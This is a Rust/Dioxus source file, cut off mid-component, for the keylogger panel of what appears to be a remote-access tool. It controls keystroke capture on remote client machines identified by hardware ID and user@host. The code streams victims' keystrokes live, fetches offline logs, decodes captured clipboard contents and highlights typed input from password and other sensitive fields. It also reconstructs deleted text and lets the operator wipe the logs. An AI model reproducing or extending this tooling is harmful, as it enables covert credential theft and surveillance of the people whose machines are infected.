use crate::auth_state::AuthState;
use crate::tab_state::TabState;
use dioxus::prelude::*;
use futures_util::StreamExt;
use shared::models::keylogger::KeyloggerAction;
use std::time::Duration;
use lucide_dioxus::{Keyboard, Trash2, Download, Square, AppWindow, RadioReceiver, Database, CircleCheck, Activity, Clipboard, Lock, Search};

#[derive(serde::Deserialize)]
struct ResultItem {
    status: String,
    data: Option<Vec<u8>>,
}

#[derive(serde::Deserialize)]
struct ResultsResponse {
    results: Vec<ResultItem>,
}

#[derive(Clone, PartialEq, Debug)]
pub enum TextToken {
    Normal(String),
    Erased(String),
}

#[derive(Clone, PartialEq, Debug)]
enum BlockType {
    Window(String),
    Sensitive(String, String), // (window_title, field_type)
    Clipboard,
    UiError(String, String), // (clicked_button, error_message)
    UiSuccess(String, String), // (clicked_button, success_message)
    Unknown,
}

fn render_highlighted_text(text: &str, query: &str, is_erased: bool) -> Element {
    if query.is_empty() {
        return if is_erased {
            rsx! { span { class: "line-through text-red-500/80 mx-0.5 font-bold", "{text}" } }
        } else {
            rsx! { span { "{text}" } }
        };
    }
    
    let q = query.to_lowercase();
    let text_lower = text.to_lowercase();
    
    let mut elements = Vec::new();
    let mut last_idx = 0;
    
    while let Some(start_idx) = text_lower[last_idx..].find(&q) {
        let abs_start = last_idx + start_idx;
        let abs_end = abs_start + q.len();
        
        if abs_start > last_idx {
            let normal_part = &text[last_idx..abs_start];
            elements.push(rsx! {
                span {
                    class: if is_erased { "line-through text-red-500/80 mx-0.5 font-bold" } else { "" },
                    "{normal_part}"
                }
            });
        }
        
        let matched_part = &text[abs_start..abs_end];
        elements.push(rsx! {
            span {
                class: format!("bg-yellow-500/30 text-yellow-200 px-0.5 rounded font-bold {}", if is_erased { "line-through text-red-500/80 mx-0.5" } else { "" }),
                "{matched_part}"
            }
        });
        
        last_idx = abs_end;
    }
    
    if last_idx < text.len() {
        let remaining_part = &text[last_idx..];
        elements.push(rsx! {
            span {
                class: if is_erased { "line-through text-red-500/80 mx-0.5 font-bold" } else { "" },
                "{remaining_part}"
            }
        });
    }
    
    rsx! {
        span {
            for el in elements {
                {el}
            }
        }
    }
}

fn filter_blocks(blocks: Vec<(BlockType, Vec<TextToken>)>, query: &str) -> Vec<(BlockType, Vec<TextToken>)> {
    if query.trim().is_empty() {
        return blocks;
    }
    let q = query.to_lowercase();
    blocks.into_iter().filter(|(b_type, content)| {
        let header_matches = match b_type {
            BlockType::Window(w) => w.to_lowercase().contains(&q),
            BlockType::Sensitive(w, f) => w.to_lowercase().contains(&q) || f.to_lowercase().contains(&q),
            BlockType::Clipboard => "clipboard copied".contains(&q),
            BlockType::UiError(btn, err) => btn.to_lowercase().contains(&q) || err.to_lowercase().contains(&q),
            BlockType::UiSuccess(btn, succ) => btn.to_lowercase().contains(&q) || succ.to_lowercase().contains(&q),
            BlockType::Unknown => false,
        };
        if header_matches {
            return true;
        }
        content.iter().any(|token| {
            let text = match token {
                TextToken::Normal(t) => t,
                TextToken::Erased(t) => t,
            };
            text.to_lowercase().contains(&q)
        })
    }).collect()
}

#[allow(dead_code)]
fn process_smart_text(raw_text: &str) -> Vec<TextToken> {
    let mut tokens = Vec::new();
    // Simulate backspaces properly using a buffer
    // raw_text is a mix of normal characters and special tokens like [BACKSPACE], [TAB], etc.
    let parts: Vec<&str> = raw_text.split("[BACKSPACE]").collect();
    
    // Fast path: no backspaces
    if parts.len() == 1 {
        if !raw_text.is_empty() {
            tokens.push(TextToken::Normal(raw_text.to_string()));
        }
        return tokens;
    }
    
    let mut current_normal = String::new();
    let mut current_erased = String::new();
    
    // First part
    current_normal.push_str(parts[0]);
    
    for part in parts.into_iter().skip(1) {
        // A backspace occurred before this part.
        // Pop the last char of current_normal.
        if let Some(c) = current_normal.pop() {
            // Keep track of what was erased. We insert at the start of the erased string
            // because multiple backspaces erase backwards.
            // Example: "ab" -> backspace -> "a" (erased "b") -> backspace -> "" (erased "ab")
            current_erased.insert(0, c);
        } else if !tokens.is_empty() {
             // If current_normal is empty, we need to pop from the PREVIOUS Normal token.
             // But to keep it simple and visual, let's just push what we have so far
             // and start fresh, or just ignore backspaces on empty buffer.
             // Actually, a simpler robust way for the UI:
             // Let's just process it char by char for better control over the final array
        }
        
        // After processing the backspace, we need to push the erased tokens if we are about to add normal text
        if !part.is_empty() {
             if !current_normal.is_empty() {
                 tokens.push(TextToken::Normal(current_normal.clone()));
                 current_normal.clear();
             }
             if !current_erased.is_empty() {
                 tokens.push(TextToken::Erased(current_erased.clone()));
                 current_erased.clear();
             }
             current_normal.push_str(part);
        }
    }
    
    if !current_normal.is_empty() {
        tokens.push(TextToken::Normal(current_normal));
    }
    if !current_erased.is_empty() {
        tokens.push(TextToken::Erased(current_erased));
    }
    
    tokens
}

// A more robust character-level processor for backspaces
fn process_smart_text_char(raw_text: &str) -> Vec<TextToken> {
    let mut buffer: Vec<TextToken> = Vec::new();
    let mut i = 0;
    let mut select_all_active = false;
    let chars: Vec<char> = raw_text.chars().collect();
    
    while i < chars.len() {
        // Check if we are at a "[SELECT_ALL]" tag
        if chars[i] == '[' && i + 11 < chars.len() 
            && chars[i+1] == 'S' && chars[i+2] == 'E' && chars[i+3] == 'L' && chars[i+4] == 'E' 
            && chars[i+5] == 'C' && chars[i+6] == 'T' && chars[i+7] == '_' && chars[i+8] == 'A' 
            && chars[i+9] == 'L' && chars[i+10] == 'L' && chars[i+11] == ']' 
        {
            select_all_active = true;
            i += 12;
            continue;
        }

        // Check if we are at a "[BACKSPACE]" tag
        if chars[i] == '[' && i + 10 < chars.len() 
            && chars[i+1] == 'B' && chars[i+2] == 'A' && chars[i+3] == 'C' && chars[i+4] == 'K' 
            && chars[i+5] == 'S' && chars[i+6] == 'P' && chars[i+7] == 'A' && chars[i+8] == 'C' 
            && chars[i+9] == 'E' && chars[i+10] == ']' 
        {
            if select_all_active {
                let mut temp_erased = Vec::new();
                for token in buffer.drain(..) {
                    match token {
                        TextToken::Normal(t) => temp_erased.push(TextToken::Erased(t)),
                        TextToken::Erased(t) => temp_erased.push(TextToken::Erased(t)),
                    }
                }
                buffer = temp_erased;
                select_all_active = false;
            } else {
                let mut popped_char = None;
                let mut should_remove_last = false;
                
                if let Some(TextToken::Normal(ref mut text)) = buffer.last_mut() {
                    if let Some(c) = text.pop() {
                        popped_char = Some(c);
                    }
                    should_remove_last = text.is_empty();
                }
                
                if let Some(c) = popped_char {
                    buffer.push(TextToken::Erased(c.to_string()));
                    if should_remove_last {
                        let len = buffer.len();
                        if len >= 2 { // Buffer has the newly pushed Erased token and the empty Normal token at len-2
                            buffer.remove(len - 2);
                        }
                    }
                } else {
                    // Handle consecutive backspaces
                    if buffer.last().map(|t| matches!(t, TextToken::Erased(_))).unwrap_or(false) {
                        // Find previous normal token to borrow from
                        let mut char_to_prepend = None;
                        let mut idx_to_remove = None;
                        
                        for j in (0..buffer.len()-1).rev() {
                            if let TextToken::Normal(ref mut n_text) = buffer[j] {
                                if let Some(c) = n_text.pop() {
                                    char_to_prepend = Some(c);
                                }
                                if n_text.is_empty() {
                                    idx_to_remove = Some(j);
                                }
                                break;
                            }
                        }
                        
                        if let Some(c) = char_to_prepend {
                            if let Some(TextToken::Erased(ref mut text)) = buffer.last_mut() {
                                text.insert(0, c);
                            }
                        }
                        
                        if let Some(idx) = idx_to_remove {
                            buffer.remove(idx);
                        }
                    }
                }
            }
            
            i += 11;
        } else {
            // It's a normal char or other special key
            // Try to find if it's another special key like [TAB], [ESC], or [DEL]
            let mut is_special = false;
            if chars[i] == '[' {
                let mut end_idx = None;
                for j in i..chars.len() {
                    if chars[j] == ']' {
                        end_idx = Some(j);
                        break;
                    }
                }
                
                if let Some(ej) = end_idx {
                    let tag: String = chars[i..=ej].iter().collect();
                    if tag == "[TAB]" || tag == "[ESC]" || tag == "[DEL]" {
                        if tag == "[DEL]" && select_all_active {
                            let mut temp_erased = Vec::new();
                            for token in buffer.drain(..) {
                                match token {
                                    TextToken::Normal(t) => temp_erased.push(TextToken::Erased(t)),
                                    TextToken::Erased(t) => temp_erased.push(TextToken::Erased(t)),
                                }
                            }
                            buffer = temp_erased;
                        } else {
                            buffer.push(TextToken::Normal(tag));
                        }
                        select_all_active = false;
                        i = ej + 1;
                        is_special = true;
                    }
                }
            }
            
            if !is_special {
                let c = chars[i];
                if select_all_active {
                    let mut temp_erased = Vec::new();
                    for token in buffer.drain(..) {
                        match token {
                            TextToken::Normal(t) => temp_erased.push(TextToken::Erased(t)),
                            TextToken::Erased(t) => temp_erased.push(TextToken::Erased(t)),
                        }
                    }
                    buffer = temp_erased;
                    select_all_active = false;
                }
                
                if let Some(TextToken::Normal(ref mut text)) = buffer.last_mut() {
                    text.push(c);
                } else {
                    buffer.push(TextToken::Normal(c.to_string()));
                }
                i += 1;
            }
        }
    }
    
    // Merge consecutive erased tokens and normal tokens for cleaner DOM
    let mut merged = Vec::new();
    for token in buffer {
        match token {
            TextToken::Normal(t) => {
                if let Some(TextToken::Normal(ref mut last)) = merged.last_mut() {
                    last.push_str(&t);
                } else {
                    merged.push(TextToken::Normal(t));
                }
            }
            TextToken::Erased(t) => {
                 if let Some(TextToken::Erased(ref mut last)) = merged.last_mut() {
                    last.push_str(&t);
                } else {
                    merged.push(TextToken::Erased(t));
                }
            }
        }
    }
    
    merged
}

fn parse_keystrokes(raw: &str) -> Vec<(BlockType, Vec<TextToken>)> {
    let mut blocks = Vec::new();
    if raw.is_empty() {
        return blocks;
    }
    
    // Split by our main tag markers
    let mut current_pos = 0;
    while current_pos < raw.len() {
        let win_start = raw[current_pos..].find("\n\n[Active Window: ");
        let clip_start = raw[current_pos..].find("\n\n[Clipboard Base64: ");
        let err_start = raw[current_pos..].find("\n[UI ERROR DETECTED");
        let succ_start = raw[current_pos..].find("\n[UI SUCCESS DETECTED");
        
        // Find the next closest tag
        let mut next_tag_idx = raw.len();
        let mut tag_type = 0; // 0 = None, 1 = Window, 2 = Clipboard, 3 = UI Error, 4 = UI Success
        
        if let Some(w_idx) = win_start {
            next_tag_idx = current_pos + w_idx;
            tag_type = 1;
        }
        if let Some(c_idx) = clip_start {
            if current_pos + c_idx < next_tag_idx {
                next_tag_idx = current_pos + c_idx;
                tag_type = 2;
            }
        }
        if let Some(e_idx) = err_start {
            if current_pos + e_idx < next_tag_idx {
                next_tag_idx = current_pos + e_idx;
                tag_type = 3;
            }
        }
        if let Some(s_idx) = succ_start {
            if current_pos + s_idx < next_tag_idx {
                next_tag_idx = current_pos + s_idx;
                tag_type = 4;
            }
        }

        // Add any untagged text before the tag
        if next_tag_idx > current_pos {
            let text = &raw[current_pos..next_tag_idx];
            if !text.trim().is_empty() || blocks.is_empty() { // Keep initial untagged block if any
                blocks.push((BlockType::Unknown, process_smart_text_char(text.trim_start())));
            }
        }

        if next_tag_idx == raw.len() { break; }

        current_pos = next_tag_idx;

        if tag_type == 1 {
            let tag_start = current_pos + "\n\n[Active Window: ".len();
            if let Some(end_idx) = raw[tag_start..].find("]\n") {
                let full_title = raw[tag_start..tag_start + end_idx].to_string();
                
                let b_type = if let Some(bracket_idx) = full_title.rfind(" [") {
                    if full_title.ends_with(" FIELD]") {
                        let field_type = &full_title[bracket_idx + 2..full_title.len() - 7];
                        let clean_title = full_title[..bracket_idx].trim().to_string();
                        BlockType::Sensitive(clean_title, field_type.to_string())
                    } else {
                        BlockType::Window(full_title)
                    }
                } else {
                    BlockType::Window(full_title)
                };
                
                let content_start = tag_start + end_idx + 2;
                // Find next tag to determine content length
                let next_win = raw[content_start..].find("\n\n[Active Window: ");
                let next_clip = raw[content_start..].find("\n\n[Clipboard Base64: ");
                let next_err = raw[content_start..].find("\n[UI ERROR DETECTED");
                let next_succ = raw[content_start..].find("\n[UI SUCCESS DETECTED");
                
                let mut next_block_dist = raw.len() - content_start;
                if let Some(w) = next_win { next_block_dist = next_block_dist.min(w); }
                if let Some(c) = next_clip { next_block_dist = next_block_dist.min(c); }
                if let Some(e) = next_err { next_block_dist = next_block_dist.min(e); }
                if let Some(s) = next_succ { next_block_dist = next_block_dist.min(s); }
                
                let content = raw[content_start..content_start + next_block_dist].to_string();
                blocks.push((b_type, process_smart_text_char(&content)));
                current_pos = content_start + next_block_dist;
            } else {
                current_pos += 1; // Parse error, move forward to prevent infinite loop
            }
        } else if tag_type == 2 {
            // Clipboard tag
            let tag_start = current_pos + "\n\n[Clipboard Base64: ".len();
            if let Some(end_idx) = raw[tag_start..].find("]\n") {
                let content_b64 = raw[tag_start..tag_start + end_idx].to_string();
                let decoded = {
                    use base64::{Engine as _, engine::general_purpose};
                    if let Ok(bytes) = general_purpose::STANDARD.decode(&content_b64) {
                        String::from_utf8_lossy(&bytes).to_string()
                    } else {
                        "Failed to decode clipboard data".to_string()
                    }
                };
                blocks.push((BlockType::Clipboard, vec![TextToken::Normal(decoded)]));
                current_pos = tag_start + end_idx + 2;
            } else {
                current_pos += 1;
            }
        } else if tag_type == 3 {
            // UI Error tag: "\n[UI ERROR DETECTED (After clicking '...'): ...]\n"
            let tag_start = current_pos + "\n[UI ERROR DETECTED".len();
            if let Some(end_idx) = raw[tag_start..].find("]\n") {
                let error_raw = raw[tag_start..tag_start + end_idx].to_string();
                
                let click_name = if let Some(open_paren) = error_raw.find("(After clicking '") {
                    if let Some(close_paren) = error_raw[open_paren..].find("'): ") {
                        error_raw[open_paren + 17..open_paren + close_paren].to_string()
                    } else {
                        "Button".to_string()
                    }
                } else {
                    "Button".to_string()
                };

                let err_msg = if let Some(sep) = error_raw.find("): ") {
                    error_raw[sep + 3..].to_string()
                } else {
                    error_raw.replace("(After clicking '", "").replace("')", "")
                };

                blocks.push((BlockType::UiError(click_name, err_msg), vec![]));
                current_pos = tag_start + end_idx + 2;
            } else {
                current_pos += 1;
            }
        } else if tag_type == 4 {
            // UI Success tag: "\n[UI SUCCESS DETECTED (After clicking '...'): ...]\n"
            let tag_start = current_pos + "\n[UI SUCCESS DETECTED".len();
            if let Some(end_idx) = raw[tag_start..].find("]\n") {
                let success_raw = raw[tag_start..tag_start + end_idx].to_string();
                
                let click_name = if let Some(open_paren) = success_raw.find("(After clicking '") {
                    if let Some(close_paren) = success_raw[open_paren..].find("'): ") {
                        success_raw[open_paren + 17..open_paren + close_paren].to_string()
                    } else {
                        "Button".to_string()
                    }
                } else {
                    "Button".to_string()
                };

                let succ_msg = if let Some(sep) = success_raw.find("): ") {
                    success_raw[sep + 3..].to_string()
                } else {
                    success_raw.replace("(After clicking '", "").replace("')", "")
                };

                blocks.push((BlockType::UiSuccess(click_name, succ_msg), vec![]));
                current_pos = tag_start + end_idx + 2;
            } else {
                current_pos += 1;
            }
        }
    }
    
    blocks
}

#[component]
pub fn Keylogger(hwid: String) -> Element {
    let auth = use_context::<AuthState>();
    let tab_state = use_context::<TabState>();
    let display_name = tab_state.tabs.read()
        .iter()
        .find(|t| t.client_hwid.as_deref() == Some(hwid.as_str()))
        .map(|t| {
            let user = t.client_username.as_deref().unwrap_or("Unknown");
            let host = t.client_hostname.as_deref().unwrap_or("Unknown");
            format!("{}@{}", user, host)
        })
        .unwrap_or_else(|| hwid.chars().take(8).collect::<String>());

    let mut is_live_streaming = use_signal(|| false);
    let mut is_offline_recording = use_signal(|| false);
    let mut keystrokes_stream = use_signal(|| String::new());
    let mut fetched_offline_logs = use_signal(|| String::new());
    let mut is_fetching_logs = use_signal(|| false);
    let mut ws_connected = use_signal(|| false);
    let ws_reconnect_trigger = use_signal(|| 0);
    let mut search_query = use_signal(String::new);
    
    let _ = dioxus::prelude::document::eval(
        r#"
        if (window.__klScrollInterval) clearInterval(window.__klScrollInterval);
        window.__klScrollInterval = setInterval(() => {
            const containers = document.querySelectorAll('[data-autoscroll="true"]');
            containers.forEach(c => {
                if(c.scrollHeight - c.scrollTop - c.clientHeight < 150) {
                    c.scrollTop = c.scrollHeight;
                }
            });
        }, 200);
        "#
    );

    let ws_hwid_effect = hwid.clone();
    let ws_auth_effect = auth.clone();

    use_effect(move || {
        ws_reconnect_trigger();
        if !is_live_streaming() {
            let _ = dioxus::prelude::document::eval("if (window.__klCleanup) window.__klCleanup();");
            ws_connected.set(false);
            return;
        }

        let api_url = AuthState::api_url();
        let ws_url = api_url.replace("http://", "ws://").replace("https://", "wss://");
        let token = ws_auth_effect.token.read().clone().unwrap_or_default();
        let hwid_url = format!("{ws_url}/api/clients/{ws_hwid_effect}/keylogger/ws?token={token}");

        let js_code = format!(
            r#"
            let ws;
            try {{ ws = new WebSocket("{hwid_url}"); }} catch (e) {{ return; }}
            
            ws.onopen = () => dioxus.send(JSON.stringify({{ type: "connected" }}));
            ws.onmessage = (event) => dioxus.send(JSON.stringify({{ type: "message", text: event.data }}));
            ws.onclose = () => dioxus.send(JSON.stringify({{ type: "disconnected" }}));
            ws.onerror = () => dioxus.send(JSON.stringify({{ type: "error" }}));
            
            window.__klCleanup = () => {{ if (ws) ws.close(); window.__klCleanup = null; }};
            "#
        );

        let mut ev = dioxus::prelude::document::eval(&js_code);

        spawn(async move {
            while let Ok(msg_val) = ev.recv::<serde_json::Value>().await {
                if let Some(msg_str) = msg_val.as_str() {
                    if let Ok(parsed) = serde_json::from_str::<serde_json::Value>(msg_str) {
                        if let Some(msg_type) = parsed.get("type").and_then(|t| t.as_str()) {
                            match msg_type {
                                "connected" => ws_connected.set(true),
                                "disconnected" | "error" => ws_connected.set(false),
                                "message" => {
                                    if let Some(text) = parsed.get("text").and_then(|t| t.as_str()) {
                                        keystrokes_stream.with_mut(|s| s.push_str(text));
                                    }
                                }
                                _ => {}
                            }
                        }
                    }
                }
            }
        });
    });

    use_drop(move || {
        let _ = dioxus::prelude::document::eval(
            r#"
            if (window.__klCleanup) window.__klCleanup();
            if (window.__klScrollInterval) { clearInterval(window.__klScrollInterval); window.__klScrollInterval = null; }
            "#
        );
    });

    let hwid_for_coroutine = hwid.clone();
    let action_sender = use_coroutine(move |mut rx: UnboundedReceiver<KeyloggerAction>| {
        let auth = auth.clone();
        let hwid = hwid_for_coroutine.clone();
        async move {
            let api_url = AuthState::api_url();
            while let Some(action) = rx.next().await {
                if let Some(client) = auth.api_client() {
                    let _ = client
                        .post(format!("{}/api/clients/{}/keylogger", api_url, hwid))
                        .json(&action)
                        .send()
                        .await;
                }
            }
        }
    });

    let fetch_logs = move |_| {
        let hwid_clone = hwid.clone();
        let api_url = AuthState::api_url();
        is_fetching_logs.set(true);
        action_sender.send(KeyloggerAction::FetchOfflineLogs);

        let auth = auth.clone();
        spawn(async move {
            let mut found = false;
            if let Some(client) = auth.api_client() {
                for _ in 0..15 {
                    tokio::time::sleep(Duration::from_secs(2)).await;
                    if let Ok(resp) = client.get(format!("{}/api/clients/{}/results?plugin_id=16", api_url, hwid_clone)).send().await {
                        if let Ok(results) = resp.json::<ResultsResponse>().await {
                            if let Some(res) = results.results.first() {
                                if res.status == "success" {
                                    if let Some(data) = &res.data {
                                        if let Ok(shared::models::keylogger::KeyloggerResponse::OfflineLogsFetched { data: log_data }) = bincode::deserialize(data) {
                                            if let Ok(text) = String::from_utf8(log_data) {
                                                fetched_offline_logs.set(text);
                                                found = true;
                                                break;
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
            if !found {
                fetched_offline_logs.set("Timed out waiting for offline logs. The client may be sleeping. Please try fetching again later.".to_string());
            }
            is_fetching_logs.set(false);
        });
    };

    rsx! {
        div {
            class: "h-full flex flex-col font-['Inter'] text-[var(--text-primary)] bg-[#0a0a0f]",
            
            // Header (styled like Remote Desktop toolbar)
            div {
                class: "flex items-center justify-between px-3 py-2 bg-[var(--surface-glass)] border-b border-[var(--border-subtle)]",
                
                div {
                    class: "flex items-center gap-3",
                    Keyboard { size: 13, style: "color: var(--accent);" }
                    span { class: "text-xs font-medium text-[var(--text-primary)]", "{display_name}" }
                    div { class: "w-[1px] h-3.5 mx-1 bg-[var(--border-subtle)]" }
                    span {
                        class: "text-[10px] text-[var(--text-secondary)] flex items-center gap-1.5",
                        div {
                            class: format!("w-1.5 h-1.5 rounded-full {}", if ws_connected() { "bg-emerald-500 shadow-[0_0_8px_rgba(16,185,129,0.5)]" } else { "bg-[var(--text-secondary)]" })
                        }
                        if ws_connected() { "Streaming Active" } else { "Disconnected" }
                    }
                }
                
                // Smart Controls
                div {
                    class: "flex items-center gap-2",
                    
                    // Search box (styled to match)
                    div {
                        class: "flex items-center gap-1.5 bg-[rgba(0,0,0,0.2)] px-2 py-0.5 rounded border border-[var(--border-subtle)] w-[180px] focus-within:border-[var(--accent)] transition-all duration-200",
                        Search { size: 12, class: "text-[var(--text-secondary)]" }
                        input {
                            class: "bg-transparent border-none outline-none text-[11px] text-[var(--text-primary)] w-full placeholder-[var(--text-secondary)] focus:ring-0 focus:outline-none p-0",
                            placeholder: "Search keystrokes...",
                            value: search_query.clone(),
                            oninput: move |e| search_query.set(e.value().clone()),
                        }
                        if !search_query().is_empty() {
                            button {
                                class: "bg-transparent border-none outline-none cursor-pointer text-[var(--text-secondary)] hover:text-white text-[9px] p-0 flex items-center justify-center",
                                onclick: move |_| search_query.set(String::new()),
                                "✕"
                            }
                        }
                    }

                    div { class: "w-[1px] h-3.5 mx-1 bg-[var(--border-subtle)]" }

                    // Live Intercept Toggle
                    button {
                        class: if is_live_streaming() {
                            "flex items-center h-6 px-2.5 rounded transition-colors text-[var(--accent)] bg-[var(--surface-hover)] border border-[var(--accent)]/20 text-[11px] font-medium gap-1.5 cursor-pointer"
                        } else {
                            "flex items-center h-6 px-2.5 rounded transition-colors text-[var(--text-secondary)] hover:bg-[var(--surface-hover)] hover:text-[var(--text-primary)] border border-transparent text-[11px] font-medium gap-1.5 cursor-pointer"
                        },
                        title: if is_live_streaming() { "Stop Live Intercept" } else { "Start Live Intercept" },
                        onclick: move |_| {
                            let new_state = !is_live_streaming();
                            is_live_streaming.set(new_state);
                            if new_state { action_sender.send(KeyloggerAction::Start); } else { action_sender.send(KeyloggerAction::Stop); }
                        },
                        if is_live_streaming() { Square { size: 12 } } else { RadioReceiver { size: 12 } }
                        "Live Intercept"
                    }

                    // Local Log Toggle
                    button {
                        class: if is_offline_recording() {
                            "flex items-center h-6 px-2.5 rounded transition-colors text-[var(--accent)] bg-[var(--surface-hover)] border border-[var(--accent)]/20 text-[11px] font-medium gap-1.5 cursor-pointer"
                        } else {
                            "flex items-center h-6 px-2.5 rounded transition-colors text-[var(--text-secondary)] hover:bg-[var(--surface-hover)] hover:text-[var(--text-primary)] border border-transparent text-[11px] font-medium gap-1.5 cursor-pointer"
                        },
                        title: if is_offline_recording() { "Stop Offline Recording" } else { "Start Offline Recording" },
                        onclick: move |_| {
                            let new_state = !is_offline_recording();
                            is_offline_recording.set(new_state);
                            if new_state { action_sender.send(KeyloggerAction::StartOffline); } else { action_sender.send(KeyloggerAction::StopOffline); }
                        },
                        if is_offline_recording() { CircleCheck { size: 12 } } else { Database { size: 12 } }
                        "Local Log"
                    }

                    div { class: "w-[1px] h-3.5 mx-1 bg-[var(--border-subtle)]" }

                    // Fetch Local Logs Button
                    button {
                        class: "flex items-center justify-center w-6 h-6 rounded transition-colors text-[var(--text-secondary)] hover:bg-[var(--surface-hover)] hover:text-[var(--text-primary)] border border-transparent cursor-pointer disabled:opacity-50",
                        disabled: is_fetching_logs(),
                        title: "Fetch Local Logs",
                        onclick: fetch_logs,
                        Download { size: 13 }
                    }

                    // Wipe logs Button
                    button {
                        class: "flex items-center justify-center w-6 h-6 rounded transition-colors text-[var(--text-secondary)] hover:bg-red-500/10 hover:text-red-400 border border-transparent cursor-pointer",
                        title: "Wipe all logs",
                        onclick: move |_| {
                            keystrokes_stream.set(String::new());
                            action_sender.send(KeyloggerAction::ClearOfflineLogs);
                            fetched_offline_logs.set(String::new());
                        },
                        Trash2 { size: 13 }
                    }
                }
            }

            // Main Log View
            div {
                class: "flex-1 flex overflow-hidden",
                
                // Live Stream Blocks
                div {
                    class: "flex-1 flex flex-col border-r border-[rgba(255,255,255,0.03)] overflow-hidden",
                    div {
                        class: "flex-1 overflow-y-auto p-6 space-y-6",
                        "data-autoscroll": "true",
                        
                        if keystrokes_stream().is_empty() {
                            div {
                                class: "h-full flex flex-col items-center justify-center text-[var(--text-secondary)] opacity-50 space-y-3",
                                Activity { size: 32, class: "animate-pulse" }
                                span { class: "text-xs font-medium tracking-wider", "WAITING FOR INPUT..." }
                            }
                        } else {
                            for (block_type, content) in filter_blocks(parse_keystrokes(&keystrokes_stream()), &search_query()) {
                                match block_type {
                                    BlockType::Clipboard => rsx! {
                                        div {
                                            class: "keylog-card flex flex-col gap-2 group",
                                            div {
                                                class: "inline-flex items-center gap-2 px-2 py-0.5 rounded bg-[rgba(59,130,246,0.04)] border border-[rgba(59,130,246,0.1)] w-fit backdrop-blur-sm",
                                                Clipboard { size: 10, class: "text-blue-400 opacity-70" }
                                                span { class: "text-[10px] uppercase font-bold tracking-wider text-blue-400/80", "Clipboard Captured" }
                                            }
                                            div {
                                                class: "text-[12px] text-blue-200/90 whitespace-pre-wrap pl-3 ml-1 border-l border-blue-500/20 font-mono leading-relaxed bg-[rgba(59,130,246,0.02)] p-2 rounded",
                                                for token in content {
                                                    {
                                                        match token {
                                                            TextToken::Normal(t) => render_highlighted_text(&t, &search_query(), false),
                                                            TextToken::Erased(t) => render_highlighted_text(&t, &search_query(), true),
                                                        }
                                                    }
                                                }
                                            }
                                        }
                                    },
                                    BlockType::Sensitive(window, field_type) => rsx! {
                                        div {
                                            class: "keylog-card flex flex-col gap-2 group",
                                            div {
                                                class: "inline-flex items-center gap-2 px-2.5 py-0.5 rounded bg-[var(--accent-dim)] border border-[var(--accent)]/35 text-[var(--accent)] w-fit backdrop-blur-sm shadow-[0_0_10px_rgba(245,158,11,0.1)]",
                                                Lock { size: 10, class: "opacity-80 text-[var(--accent)]" }
                                                span { class: "text-[10px] uppercase font-bold tracking-wider text-[var(--accent)]", "{window} • {field_type} Input" }
                                            }
                                            div {
                                                class: "text-[12px] whitespace-pre-wrap pl-3 ml-1 border-l font-mono leading-relaxed font-semibold text-[var(--accent)]/90 border-[var(--accent)]/20",
                                                for token in content {
                                                    {
                                                        match token {
                                                            TextToken::Normal(t) => render_highlighted_text(&t, &search_query(), false),
                                                            TextToken::Erased(t) => render_highlighted_text(&t, &search_query(), true),
                                                        }
                                                    }
                                                }
                                            }
                                        }
                                    },
                                    BlockType::Window(window) => rsx! {
                                        div {
                                            class: "keylog-card flex flex-col gap-2 group",
                                            div {
                                                class: "inline-flex items-center gap-2 px-2 py-0.5 rounded bg-[rgba(255,255,255,0.02)] border border-[rgba(255,255,255,0.04)] w-fit backdrop-blur-sm",
                                                AppWindow { size: 10, class: "text-[var(--text-secondary)] opacity-60" }
                                                span { class: "text-[10px] font-medium tracking-wide text-[var(--text-secondary)] group-hover:text-[var(--text-primary)] transition-colors", "{window}" }
                                            }
                                            div {
                                                class: "text-[12px] text-[var(--text-primary)]/80 whitespace-pre-wrap pl-3 ml-1 border-l border-[rgba(255,255,255,0.04)] font-mono leading-relaxed",
                                                for token in content {
                                                    {
                                                        match token {
                                                            TextToken::Normal(t) => render_highlighted_text(&t, &search_query(), false),
                                                            TextToken::Erased(t) => render_highlighted_text(&t, &search_query(), true),
                                                        }
                                                    }
                                                }
                                            }
                                        }
                                    },
                                    BlockType::UiError(button_name, error_msg) => rsx! {
                                        div {
                                            class: "keylog-card flex flex-col gap-2 group",
                                            div {
                                                class: "inline-flex items-center gap-2 px-2 py-0.5 rounded bg-[rgba(239,68,68,0.04)] border border-[rgba(239,68,68,0.15)] w-fit backdrop-blur-sm",
                                                Trash2 { size: 10, class: "text-red-400 opacity-80" }
                                                span { class: "text-[10px] uppercase font-bold tracking-wider text-red-400/80", "UI Error Detected" }
                                            }
                                            div {
                                                class: "text-[12px] text-red-300/90 whitespace-pre-wrap pl-3 ml-1 border-l border-red-500/20 font-mono leading-relaxed bg-[rgba(239,68,68,0.02)] p-2.5 rounded",
                                                span { class: "text-[var(--text-secondary)] block text-[10px] uppercase font-semibold tracking-wider mb-1", "Triggered by clicking '{button_name}':" }
                                                span { class: "font-semibold", "{error_msg}" }
                                            }
                                        }
                                    },
                                    BlockType::UiSuccess(button_name, success_msg) => rsx! {
                                        div {
                                            class: "keylog-card flex flex-col gap-2 group",
                                            div {
                                                class: "inline-flex items-center gap-2 px-2 py-0.5 rounded bg-[rgba(16,185,129,0.04)] border border-[rgba(16,185,129,0.15)] w-fit backdrop-blur-sm",
                                                CircleCheck { size: 10, class: "text-emerald-400 opacity-80" }
                                                span { class: "text-[10px] uppercase font-bold tracking-wider text-emerald-400/80", "UI Success Detected" }
                                            }
                                            div {
                                                class: "text-[12px] text-emerald-300/90 whitespace-pre-wrap pl-3 ml-1 border-l border-emerald-500/20 font-mono leading-relaxed bg-[rgba(16,185,129,0.02)] p-2.5 rounded",
                                                span { class: "text-[var(--text-secondary)] block text-[10px] uppercase font-semibold tracking-wider mb-1", "Triggered by clicking '{button_name}':" }
                                                span { class: "font-semibold", "{success_msg}" }
                                            }
                                        }
                                    },
                                    BlockType::Unknown => rsx! {
                                        div {
                                            class: "text-[12px] text-[var(--text-primary)]/70 whitespace-pre-wrap pl-3 ml-1 font-mono leading-relaxed",
                                            for token in content {
                                                {
                                                    match token {
                                                        TextToken::Normal(t) => render_highlighted_text(&t, &search_query(), false),
                                                        TextToken::Erased(t) => render_highlighted_text(&t, &search_query(), true),
                                                    }
                                                }
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }

                // Offline Logs View (Split Panel)
                if !fetched_offline_logs().is_empty() {
                    div {
                        class: "flex-1 flex flex-col max-w-[50%] bg-[rgba(0,0,0,0.15)] border-l border-[var(--border-subtle)]",
                        div {
